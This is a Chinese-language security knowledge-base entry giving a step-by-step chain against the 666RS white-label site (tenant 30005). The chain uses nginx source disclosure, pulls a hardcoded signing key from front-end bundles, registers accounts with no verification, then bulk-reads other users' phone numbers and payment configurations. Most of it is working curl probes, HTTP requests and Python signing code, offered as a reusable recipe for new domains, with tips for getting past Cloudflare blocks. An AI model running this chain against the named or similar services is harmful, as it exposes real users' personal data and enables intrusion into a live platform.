# 666RS 白标（租户 30005 / tpl23）新投放前端域：前端明文签名 key + 注册零验证 → 自注册读真实用户手机号

> 关联：源码回显部分同 **KB 1062**（平台级 nginx 模板缺陷）；注册+硬编码 key+PII 同形态打法见 **KB 1059**（租户 30013 / zzpknavi.com）。本条是租户 **30005（666RS.COM）** 首次记录完整「注册 → 会话 → PII」链路的新域实例，bundle 与签名 key 为该租户特有。

## 一句话

同一运营方的白标站群每上一批新投放域，都会原样继承平台级弱点：`/public/` 源码零认证回显 + 前端 bundle 明文硬编码全接口 MD5 签名 key + 手机号注册开关全开且短信/图形/邀请码三项服务端校验为 0。拿到任一新域按本文 5 步即可判层、提 key、零验证注册、批量读 PII 与资金配置。

## 前置条件

- 目标前端域公网 HTTPS 可达。本例整个 zone 由 Cloudflare 通配代理：A=104.18.30.59 / 104.18.31.59，任意子域解析到同一 CF IP，无 CNAME/MX/自有 A 记录，CT 仅 apex 与 `*.<域>`。**通配代理不意味着新租户**，租户归属要用 getHomeSetting 判。
- 无需任何既有账号 / Cookie / Token。
- 本机有 TUN / fake-IP / 全局代理时：curl 加 `--noproxy '*'`；requests 设 `trust_env=False` + `verify=False`。
- 准备一个**未注册的测试手机号**（勿对真实用户号码建号）。
- PII 只作存在性/规模证明，勿落盘外传；以下示例已全部脱敏。

## 第 0 步 判层：是不是同一平台的新域

三发全中即同 nginx/ThinkPHP6 部署模板（完整判据见 KB 1062）：

```bash
curl.exe -sk --noproxy "*" -D - "https://<TARGET>/public/index.php"
# 期望: 200, Content-Type: application/octet-stream, 812B,
#       md5 33a3025d756985df0387ca485dc1518d, 正文为未执行 PHP（<?php / namespace think; / require __DIR__ ...）

curl.exe -sk --noproxy "*" "https://<TARGET>/public/router.php"
# 期望: 200, 795B, md5 2c2683429f3307ca7350ebca4d06dbca

curl.exe -sk --noproxy "*" "https://<TARGET>/api/index.php"
# 期望: 200, 47B, {"code":4,"data":[],"msg":"Access-Token empty"}
# → 证明该主机就是该租户真实 API 后端（前端与 API 同源）
```

阴性对照：`/index.php`、`/.env`、`/.git/config`、`/config/database.php`、`/public/../.env`、`/backup.zip` 应全部 404/555B（nginx 默认页）。若这些也 200，说明配置更差或命中了别的服务，另行评估。

## 第 1 步 定租户

```http
POST /api/index/getHomeSetting HTTP/1.1
Host: <TARGET>
Front-Host: <TARGET>
Content-Type: application/json

{"ts":1700000000}
```

```json
{"code":1,"data":{"site_title":"666RS.COM","site_icon":"https://<cdn>/uploads/30005/..."}}
```

`uploads/<租户号>/` 前缀与 site_title 即租户标识（本例 30005）。新域若与已知域同租户，则共用用户库和同一签名 key，「新域」不带来新隔离。

## 第 2 步 判注册链路是否可薅（白名单接口，免 sign）

```http
POST /api/user/getRegisterSetting HTTP/1.1
Host: <TARGET>
Front-Host: <TARGET>
Content-Type: application/json

{}
```

```json
{"code":1,"data":{
  "switch_phone_register":1,
  "switch_phone_register_sms_verify":0,
  "switch_register_image_verify_code":0,
  "switch_invite_code":0,
  "cf_site_key":"",
  "alibaba_captcha_scene_id":""
}}
```

四项同时满足才继续：注册开、短信校验 0、图形校验 0、邀请码 0。

## 第 3 步 从公开前端取签名 key

1. 抓首页 HTML，列出 `assets/*.js`；
2. 重点看 `tpl23.<hash>.js` 与 `reward_bg_light.<hash>.js`。同租户构建物**逐字节稳定**，可用 md5 快速判定同模板（文件名 hash 会变，内容 md5 不变）：
   - `tpl23.<hash>.js` → md5 `9a2c9f374d20cb01afad75e1ebdbd553`
   - `reward_bg_light.<hash>.js` → md5 `deb2871570ff6250d5a9847ae2cb9247`
3. grep `createSign()` 附近的 40 位字母数字常量，即全接口签名 key。

> key 属凭据，入库不落地，用时现场提取。**同一租户所有前端域共用同一 key**（本例 666rsnavi.com 与 666rs8ie.com 的 bundle 逐字节相同），不要假设每域轮换；但跨租户 key 不同，勿跨租户复用。

## 第 4 步 算 sign 并零验证注册

签名规则（与 KB 1059 一致）：

- 参与签名的参数按**键名升序**，拼成 `k=v` 用 `&` 连接；
- 末尾追加 `&key=<KEY>`，对整串做 **MD5 小写**；
- `ts` 用当前**秒级**时间戳，先定 ts 再算 sign；
- 空值参数（`captcha_key=""`、`invite_code=""`）也要参与拼接；
- 参数值按原样，不做 URL 编码。

```python
import hashlib, time, json, requests

BASE = "https://<TARGET>"
KEY  = "<从 assets/*.js 的 createSign() 现场提取>"

def sign(p: dict) -> str:
    s = "&".join(f"{k}={p[k]}" for k in sorted(p))
    return hashlib.md5((s + "&key=" + KEY).encode()).hexdigest()

S = requests.Session(); S.trust_env = False
H = {"Content-Type": "application/json", "Front-Host": "<TARGET_HOST>"}

def call(path, body, token=None):
    body = dict(body); body["ts"] = int(time.time()); body["sign"] = sign(body)
    h = dict(H)
    if token: h["Access-Token"] = token
    r = S.post(BASE + path, headers=h, data=json.dumps(body), timeout=20, verify=False)
    print(path, r.status_code, r.text[:600])
    return r.json()
```

注册请求：

```http
POST /api/user/phoneRegister HTTP/1.1
Host: <TARGET>
Front-Host: <TARGET>
Content-Type: application/json

{"phone":"<TEST_PHONE_LOCAL>","phone_prefix":"92",
 "password":"<TEST_PASS>","password2":"<TEST_PASS>",
 "captcha_key":"","invite_code":"","hadRegister":0,
 "fingerprint":"<16位十六进制>","ts":<now>,"sign":"<md5>"}
```

成功返回：

```json
{"code":1,"data":{"accessToken":"<REDACTED>","refreshToken":"<REDACTED>"},"msg":"注册成功"}
```

无短信、无图形、无邀请码；`phone` 为去区号的本地号，`phone_prefix` 为国家码。

## 第 5 步 用 token 验证会话并读数据

认证头名是 **`Access-Token`**（不是 `Authorization`）。

```http
POST /api/user/getUserInfo HTTP/1.1
Access-Token: <accessToken>
Content-Type: application/json

{"ts":<now>,"sign":"<md5>"}
```

```json
{"code":1,"data":{"user_id":<ID>,"username":"<PHONE>","balance":0}}
```

批量读 PII（任意注册账号即可，返回其他真实用户号码）：

```http
POST /api/pddActivity/getSharePhoneNumberList HTTP/1.1
Access-Token: <accessToken>
Content-Type: application/json

{"ts":<now>,"sign":"<md5>"}
```

```json
{"code":1,"data":["92xxxxxxxxxx", "..."], "msg":"success"}
```

同 token 还可打：

| 接口 | 内容 |
|---|---|
| `/api/payment/getRechargeConfig` | 充值通道全量配置（本例 JazzCash 等） |
| `/api/payment/getPayMethodList` | 支付方式 |
| `/api/withdraw/getWithdrawConfig` | 提现配置 |
| `/api/withdraw/getWithdrawReceiveType` | 提现收款方式 |
| `/api/test/test`（**零认证**） | 邀请返佣档位配置（本例 45 档） |

## 判据（缺一不可）

1. `/public/index.php` 200 + `application/octet-stream` + 812B + md5 `33a3025d...`（同目录 `router.php` 795B 二次确认）；
2. `getHomeSetting` 能定出租户号（`uploads/<租户>/`）；
3. `getRegisterSetting` 四项开关符合（注册开、三项校验全 0）；
4. `phoneRegister` 在无短信/图形/邀请码条件下 code=1 并下发 accessToken；
5. 该 token 调 `getUserInfo` 返回自身 user_id；
6. 同 token 调 `getSharePhoneNumberList` 返回非空完整手机号数组。

## 常见失败原因

| 现象 | 原因 / 下一步 |
|---|---|
| `/public/index.php` 404 或 555B | 该域 nginx 正常或 docroot 不在 /public；不是本模板，改用 KB 1059 的注册链路单独判 |
| 200 但正文是 HTML | PHP 正常执行或命中 SPA 兜底，不是源码泄露 |
| sign 不匹配 / code=2 | 参数集多/漏、未按键名升序、空值参数被丢、ts 用毫秒或过期、key 取自错误 chunk |
| code!=1 且提示已注册 | 换未注册测试号，或 `hadRegister=1` 走登录分支 |
| 403 / Cloudflare challenge | 出口 IP 被拦，换出口 + 正常浏览器 UA；必要时用真实 A 记录 + `--resolve` 按业务域发 SNI/Host |
| 401 | 头名写错，必须是 `Access-Token` |
| bundle 里找不到 key | 发版换了打包器/混淆名；按 `createSign`、`key=`、40 位常量三种特征交叉找；同租户可拿已知域 bundle md5 对照确认是否同一构建 |

## 影响与边界

- 影响：无任何既有凭据 → 零验证注册真实账号 → 批量读取真实用户完整手机号（本例一次 15 条）、充值/支付/提现资金配置、45 档返佣配置。新域构成同租户的第二条可用入口，弱点随每个新投放域扩散。
- 边界：源码回显仅限 `/public/` 前缀，父目录 `vendor/app/config` 与 `.env/.git/backup` 均 404，**不要据此直接判定 RCE**；根因是「公开前端 key + 开放注册」叠加，单修注册或单换 key 都不能闭环。跨租户 key 不同，勿拿一个租户的 key 打另一个租户。